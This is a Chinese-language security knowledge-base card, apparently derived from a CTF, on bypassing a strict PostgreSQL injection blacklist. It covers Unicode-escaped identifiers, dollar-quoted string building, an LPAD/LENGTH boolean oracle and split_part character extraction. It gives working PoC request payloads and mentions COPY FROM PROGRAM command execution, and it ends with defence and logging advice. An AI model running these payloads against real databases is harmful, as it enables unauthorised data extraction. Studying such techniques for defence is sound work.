---
id: web-generic-sqli-postgresql-blacklist-identifier-dollar-lpad-splitpart
title: PostgreSQL 极端黑名单注入：U& 双引号标识符取列、$$拼接/LPAD 造串、LPAD+LENGTH 布尔 oracle 与 split_part/VARCHAR 逐字符外带
type: scenario
domain: web
path: web/generic/sqli
technique: postgresql-blacklist-identifier-dollar-lpad-splitpart
tags:
- postgresql
- sqli
- waf-bypass
- blacklist
- dollar-quote
- lpad
- split-part
- boolean-blind
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V989
  verified_at: '2026-11-21T16:30:38+08:00'
  notes: 已对照原文核对：U& 双引号 Unicode 标识符取列（U&"\0075... 等价 username）、$$ 与 || 及 LPAD 无单引号造串、LPAD+LENGTH((cond)::TEXT) 真4假5 布尔 oracle、split_part+VARCHAR(n) 逐字符外带、列名中 & 需编码 %26 均与原文一致；PoC 与原文脚本一致。未在真实 PostgreSQL 目标复测；原文仅给挑战环境 PostgreSQL 9.5.21，无受影响区间，affected_versions 已清空。
url: /docs/web/generic/sqli/web-generic-sqli-postgresql-blacklist-identifier-dollar-lpad-splitpart/
draft: false
kb_aliases:
- PostgreSQL 黑名单注入
- U& 双引号标识符
- U&"\0075\0073..." 列名
- $$ 美元引用绕引号
- LPAD LENGTH 布尔盲注
- split_part 逐字符
---

## 一句话结论

当 PostgreSQL 注入点的黑名单同时封禁单引号、空格、`substr/mid/concat/chr/ascii/left/right/from/where/like/...` 等常见手段时，仍可用 `U&"\0075\0073..."` 双引号 Unicode 标识符表达列名、用 `$$...$$` 美元引用与 `||`/`LPAD` 构造字符串，并用 `LPAD('admin', LENGTH((条件)::TEXT), '')` 的「true 长 4 / false 长 5」长度差做布尔 oracle，再借 `split_part(var, var::VARCHAR(n), 2)::VARCHAR(1)` 逐字符外带数据。

## 原理

- **列名可用 Unicode 转义标识符表达**：PostgreSQL 支持 `U&"..."`（双引号）作为标识符、`U&'...'`（单引号）作为字符串。`SELECT U&"\0075\0073\0065\0072\006e\0061\006d\0065"` 等价于 `SELECT "username"`，即列名；黑名单针对的是字面关键字（如 `usern`、`ame`），Unicode 转义形式不含这些子串。若写成 `U&'...'` 则只是字符串常量，得不到列值，因此双引号是区分字符串与标识符的关键。
- **字符串常量可完全不用单引号**：`$$admin$$` 是美元引用字符串；`$$a$$||$$d$$||$$m$$||$$i$$||$$n$$` 用 `||` 逐字符拼接出 `admin`，绕过对 `adm`/`min`/`'` 的封禁；`LPAD('n',5,LPAD('i',4,...))` 也可由内向外填充构造 `admin`（配合 `$$` 形式避开单引号）。
- **布尔 oracle 依赖 `::TEXT` 的长度差**：`(1=1)::TEXT` 为 `true`（长度 4），`(1=2)::TEXT` 为 `false`（长度 5）。`LPAD('admin', LENGTH((条件)::TEXT), '')` 在条件为真时把 `admin` 截成 `admi`，为假时保持 `admin`。应用逻辑通常是「查到的 username 等于 admin 才跳转」，因此页面是否出现跳转/差异即为 oracle。
- **逐字符提取不依赖 LIKE/SUBSTR**：`split_part(var, var::VARCHAR(n), 2)` 用变量自身的前 n 个字符作分隔符，返回剩余部分；再 `::VARCHAR(1)` 取第 n+1 个字符，与候选字符比较。这样即使 `like`/`substr`/`ascii`/`chr` 全部被禁，也能按偏移逐位猜解。
- **URL 编码细节**：列名表达式内的 `&` 必须编码为 `%26`，否则 PHP 会把它当作新的 GET 参数分隔符，`column` 被截断导致注入失败。
- **为什么成立**：黑名单只做正则子串匹配，而 SQL 语法中存在等价表达（转义标识符、美元引用、拼接/填充函数、类型转换与长度侧信道）；把这些等价手段组合起来即可绕过词法封禁。

## 触发条件

- 存在 PostgreSQL 注入点（如 `select $column from table where username = $name` 的 `column`/`name` 直拼），且黑名单封禁引号、空格与常用函数/关键字。
- 注入点能控制 SELECT 的列表达式与 WHERE 比较值（或至少之一）。
- 页面存在可用于区分查询结果/跳转的布尔差异（跳转、文案、状态码、长度等）。
- 数据库为 PostgreSQL（支持 `U&`、`$$`、`split_part`、`::` 类型转换）。

## 利用步骤

1. 确认注入点与黑名单：逐词 fuzz 哪些字符/函数被拦，确认单引号、空格、`substr`、`like` 等不可用。
2. 用 `U&"\0075..."` 表达所需列名：把列名字符串转成 `\xxxx` 形式的 UTF-16 码点，放入双引号标识符中（如 `U&"\0075\0073\0065\0072\006e\0061\006d\0065",U&"\0067\006f\005f\0074\006f"`）。
3. 构造 WHERE 比较值：`$$a$$||$$d$$||$$m$$||$$i$$||$$n$$` 得到 `admin`，或多层 `LPAD($$x$$,n,...)`。
4. 构造布尔 oracle：`lpad($$a$$||$$d$$||$$m$$||$$i$$||$$n$$, LENGTH((条件)::TEXT), $$a$$)`；条件真返回 `admi`（不命中真实用户、页面无跳转），假返回 `admin`（命中、跳转）。
5. 逐字符外带：条件写成 `split_part(目标变量, 目标变量::VARCHAR(offset), 2)::VARCHAR(1) = $$候选字符$$`，遍历字符集与 offset，按页面跳转差异确定每一位；黑名单字符可先用占位符跳过。
6. 先取 `USER`/`current_database()`，再取表数据；如在 CTF/实战中用于 SSRF 后续，把拿到的库名用户名用于 gopher 直连。

## PoC

```text
# 1) 用 Unicode 标识符取列（& 需编码为 %26，避免被 PHP 拆成新参数）
GET /?column=U%26"\0075\0073\0065\0072\006e\0061\006d\0065",U%26"\0067\006f\005f\0074\006f"&name=$$a$$||$$d$$||$$m$$||$$i$$||$$n$$

# 等价 SQL：
SELECT U&"\0075\0073\0065\0072\006e\0061\006d\0065",U&"\0067\006f\005f\0074\006f" FROM challenge_users WHERE username = 'admin';

# 2) 布尔 oracle：条件真 -> 'admi'（无跳转），条件假 -> 'admin'（跳转）
name=lpad($$a$$||$$d$$||$$m$$||$$i$$||$$n$$,LENGTH((USER::VARCHAR(5)=$$t$$||$$e$$||$$s$$||$$t$$)::TEXT),$$a$$)

# 3) 逐字符外带（取 USER 第 offset+1 位）
name=lpad($$a$$||$$d$$||$$m$$||$$i$$||$$n$$,LENGTH((split_part(USER,USER::VARCHAR(<offset>),2)::VARCHAR(1)=$$<char>$$)::TEXT),$$a$$)
```

## 变体与关联

- **PostgreSQL 语法/WAF 绕过总览**：`web-generic-sqli-postgresql-syntax-waf-bypass`（美元引用、CHR 拼接、`/**/` 分隔、堆叠查询）；本卡补充「标识符转义 + 长度侧信道 + split_part 无 LIKE 提取」。
- **按子句定制盲注**：`web-generic-sqli-postgresql-clause-blind-extraction`（CASE WHEN+COUNT+SIMILAR TO+pg_sleep）。
- **后续利用**：拿到用户名/库名后经 SSRF gopher 直连 PostgreSQL（见 `web-generic-ssrf-gopher-postgresql-startup-query-termination`）；有权限时可进一步 `COPY ... FROM PROGRAM` 实现命令执行。
- **其他数据库的等价技巧**：MySQL 用 `0x`/`char()`/`/**/`，MSSQL 用 `CHAR`/`+`，思路一致——找被禁语法的等价表达。

## 检测与防御

- 使用参数化查询，杜绝列名/表名拼接；列名/排序字段用白名单映射。
- 黑名单不是防护：应对输入做结构化校验与最小化数据库权限；错误信息与外显行为不要泄露查询结果差异。
- 日志监控异常 Unicode 转义标识符（`U&"`）、大量 `$$` 与 `split_part`/`LPAD` 组合的请求。
